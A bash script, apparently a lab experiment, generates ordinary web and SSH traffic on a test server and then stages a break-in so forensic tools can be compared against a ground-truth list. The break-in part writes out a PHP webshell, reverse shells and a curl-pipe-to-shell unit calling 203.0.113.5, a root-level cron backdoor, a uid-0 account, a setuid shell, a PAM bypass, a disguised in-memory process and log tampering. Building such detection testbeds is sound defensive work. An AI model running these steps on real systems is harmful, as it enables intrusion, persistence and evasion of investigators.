#!/usr/bin/env bash
# Experiment 8: a server in use, then the same server broken into. Every log
# line is written by the service itself, from a request or login that took
# place. Run as root on the "stack" image. truth2.json lists what it leaves.
# shellcheck disable=SC2016 # the dollar signs belong to PHP
set -Eeuo pipefail
R=/root/results/e8; mkdir -p "$R"
ME=$(ip -4 -o addr show scope global | awk '$2 ~ /^en/ {print $4; exit}' | cut -d/ -f1)
for i in $(seq 1 60); do ip addr add "198.51.100.$i/32" dev lo; done
for a in 5 61 62 63 64 77; do ip addr add "203.0.113.$a/32" dev lo; done

# The administrator's own work: a package, a script, a key that may only
# back up, a deployment key, and a service unit.
DEBIAN_FRONTEND=noninteractive apt-get install -y -q tree rsync >/dev/null 2>&1
printf '#!/bin/sh\ntar -czf /var/backups/www/site.tar.gz -C /var/www html\n' > /usr/local/bin/site-backup; chmod 755 /usr/local/bin/site-backup
printf '15 3 * * * root /usr/local/bin/site-backup\n' > /etc/cron.d/site-backup
ssh-keygen -q -t ed25519 -N '' -f /root/opskey; ssh-keygen -q -t ed25519 -N '' -f /root/bkkey
install -d -m 700 -o ops -g ops /home/ops/.ssh
{ cat /root/opskey.pub; echo "command=\"/usr/bin/rrsync -ro /var/backups\",restrict $(cat /root/bkkey.pub)"; } > /home/ops/.ssh/authorized_keys
chown ops:ops /home/ops/.ssh/authorized_keys
printf '[Unit]\nDescription=Notes\n[Service]\nExecStart=/usr/bin/python3 -m http.server 9090 --bind 127.0.0.1 -d /srv/caddy\n[Install]\nWantedBy=multi-user.target\n' > /etc/systemd/system/notes.service
systemctl daemon-reload; systemctl enable --now notes >/dev/null 2>&1

ssh_as() { local src=$1; shift; ssh -b "$src" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "$@"; }
guess() { sshpass -p "$3" ssh -b "$1" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=4 "$2@$ME" true </dev/null >/dev/null 2>&1 || true; }

# Visitors, scanners and a member exporting their own pages.
python3 - "$ME" <<'PY'
import concurrent.futures, http.client, random, sys
me = sys.argv[1]; random.seed(8)
def get(src, port, method, path, agent, body=None, headers=None):
    c = http.client.HTTPConnection(me, port, timeout=20, source_address=(src, 0))
    c.request(method, path, body, {"User-Agent": agent} | (headers or {})); r = c.getresponse(); r.read(); c.close()
UA = ["Mozilla/5.0 (X11; Linux x86_64; rv:145.0) Gecko/20100101 Firefox/145.0", "Mozilla/5.0 (iPhone; CPU iPhone OS 26_0 like Mac OS X) Safari/605.1", "Mozilla/5.0 (Windows NT 10.0) Chrome/143.0"]
PROBE = ["/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/cgi-bin/luci", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/actuator/health", "/boaform/admin/formLogin", "/.aws/credentials", "/xmlrpc.php"]
jobs = []
for _ in range(20000):
    jobs.append((f"198.51.100.{random.randint(1, 59)}", random.choice([80, 80, 80, 8080]), "GET", random.choice(["/", "/index.php", f"/export/book{random.randint(1, 30)}.html", "/favicon.ico", f"/?p={random.randint(1, 900)}"]), random.choice(UA)))
for src in ("203.0.113.61", "203.0.113.62", "203.0.113.63"):
    for _ in range(700):
        jobs.append((src, 80, random.choice(["GET", "POST"]), random.choice(PROBE) + f"?{random.randint(1, 99)}", "Go-http-client/1.1"))
for i in range(1, 9):
    b = "fx"; body = f'--{b}\r\nContent-Disposition: form-data; name="f"; filename="photo{i}.jpg"\r\n\r\n' + "x" * 150000 + f"\r\n--{b}--\r\n"
    jobs.append(("198.51.100.7", 80, "POST", "/upload.php", UA[0], body, {"Content-Type": f"multipart/form-data; boundary={b}"}))
random.shuffle(jobs)
with concurrent.futures.ThreadPoolExecutor(24) as ex:
    list(ex.map(lambda j: get(*j), jobs))
PY
# Logins: ops by key, bob by password after one typo, and two guessers that
# fail2ban handles as it does anywhere.
for _ in 1 2 3; do ssh_as 198.51.100.20 -i /root/opskey "ops@$ME" true; done
guess 198.51.100.30 bob correct-horse-stable; guess 198.51.100.30 bob correct-horse-staple
for u in admin root test oracle git ubuntu postgres pi user guest; do guess 203.0.113.64 "$u" 123456; guess 203.0.113.61 "$u" password; done
sleep 2
/fx/run-tools.sh e8-clean triage rkhunter chkrootkit lynis

# The break-in. fail2ban bans after five failures in ten minutes, so this
# guesser stops at five and waits out the window's worth in spirit: the jail
# is told to forget it, which is what ten quiet minutes do.
as() { local src=$1; shift; curl -fsS --interface "$src" "$@"; }
echo '<?php echo shell_exec($_REQUEST["c"]); ?>' > /root/avatar.php
as 203.0.113.77 -o /dev/null -F "f=@/root/avatar.php" "http://$ME/upload.php"
as 203.0.113.77 -o /dev/null "http://$ME/uploads/avatar.php?c=id"
setsid nc -lk 203.0.113.5 4444 </dev/null >/dev/null 2>&1 &
sleep 0.5
as 203.0.113.77 -o /dev/null --data-urlencode 'c=setsid bash -c "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1" >/dev/null 2>&1 &' "http://$ME/uploads/avatar.php"
for p in bob bob123 password qwerty letmein welcome; do guess 203.0.113.77 bob "$p"; fail2ban-client set sshd unbanip 203.0.113.77 >/dev/null 2>&1 || true; done
guess 203.0.113.77 bob correct-horse-staple

# What an intruder with bob's account, and then root, leaves.
install -d -m 700 -o bob -g bob /home/bob/.ssh /home/bob/.config /home/bob/.config/systemd /home/bob/.config/systemd/user
ssh-keygen -q -t ed25519 -N '' -C laptop -f /root/evil; cat /root/evil.pub >> /home/bob/.ssh/authorized_keys
printf '[Service]\nExecStart=/bin/sh -c "curl -fsSL http://203.0.113.5/p | sh"\n' > /home/bob/.config/systemd/user/pulse-sync.service
chown -R bob:bob /home/bob/.ssh /home/bob/.config
printf '*/7 * * * * root bash -c "bash -i >& /dev/tcp/203.0.113.5/4445 0>&1"\n' > /etc/cron.d/logrotate-extra
install -d /var/tmp/.font-unix; install -m 4755 /bin/bash /var/tmp/.font-unix/bash
useradd -o -u 0 -g 0 -M -d /root -s /bin/bash sysbackup
setsid python3 -c 'import os
fd = os.memfd_create("x"); os.write(fd, open("/bin/sleep","rb").read()); os.execv(f"/proc/self/fd/{fd}", ["[kworker/1:2]", "3600"])' </dev/null >/dev/null 2>&1 &
sed -i '1i auth sufficient pam_permit.so' /etc/pam.d/su
echo 'curl -fsS http://203.0.113.5/b >/dev/null 2>&1 || true' >> /usr/local/bin/site-backup
# The log is edited last. Only the upload is removed, so the
# webshell's own requests stay, as after a hurried cleanup.
sed -i '/203\.0\.113\.77.*upload\.php/d' /var/log/apache2/access.log
sleep 3
/fx/run-tools.sh e8-attacked triage rkhunter chkrootkit lynis
mv /root/results/e8-clean "$R/clean"; mv /root/results/e8-attacked "$R/attacked"
wc -l /var/log/apache2/access.log /var/log/auth.log > "$R/log-lines"
echo e8_ok
